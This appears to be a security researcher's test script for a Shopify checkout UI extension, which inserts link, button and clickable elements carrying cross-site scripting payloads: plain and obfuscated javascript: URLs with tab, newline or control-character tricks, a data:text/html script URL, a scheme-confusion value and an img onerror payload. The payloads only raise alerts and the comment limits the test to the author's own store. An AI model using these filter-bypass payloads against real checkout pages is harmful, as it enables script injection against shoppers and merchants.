// Checkout UI extension link test, own development store only (intent 9089). Harmless alert texts only.
(function(){
 var m=/[?&]p=([a-z]+)/.exec((function(){try{throw new Error('x')}catch(e){return String(e.stack)}})()),P=m?m[1]:'links';
 var V={js:'javascript:alert(document.domain)',tab:'\tjava\nscript:alert(document.domain)',ctl:'\u0001javascript:alert(document.domain)',data:'data:text/html,<script>alert(1)<\/script>',chk:'shopify:checkoutjavascript:alert(document.domain)',rel:'/accounts/login',ok:'https://example.com/zqok'};
 var H='<img src=zq onerror=alert(document.domain)>';
 function draw(){ var n=document.createElement('s-text'); n.appendChild(document.createTextNode('zq9089 '+P+' | origin '+self.location.origin+' '+H)); document.body.appendChild(n);
  if(P==='links') for(var k in V) ['s-link','s-button','s-clickable'].forEach(function(t){ var l=document.createElement(t); l.setAttribute('href',V[k]); l.appendChild(document.createTextNode('zqlink '+t+' '+k)); document.body.appendChild(l); });
  else { var c=document.createElement('s-chat'); c.setAttribute('id','zqchat'); c.setAttribute('inlinesize','200px'); c.setAttribute('blocksize','70px'); document.body.appendChild(c); } }
 ['purchase.checkout.cart-line-list.render-after','purchase.checkout.chat.render'].forEach(function(k){ try{ shopify.extend(k,draw); }catch(e){} });
})();
